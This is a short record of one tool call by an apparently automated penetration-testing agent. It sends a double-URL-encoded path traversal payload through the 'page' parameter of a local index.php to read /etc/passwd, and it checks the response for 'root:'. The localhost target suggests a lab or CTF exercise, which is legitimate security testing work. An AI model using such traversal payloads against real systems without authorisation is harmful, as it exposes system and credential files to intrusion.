# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试/?page=参数双重编码绕过载荷

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或文件内容特征","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"root:","method":"GET","query-params":"page=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"human_readable_thought":"测试/?page=参数双重编码绕过载荷","identifier":"page_param_double_encoding_bypass","next_movements":[{"id":"page_bypass_remaining","op":"doing"}]}
```

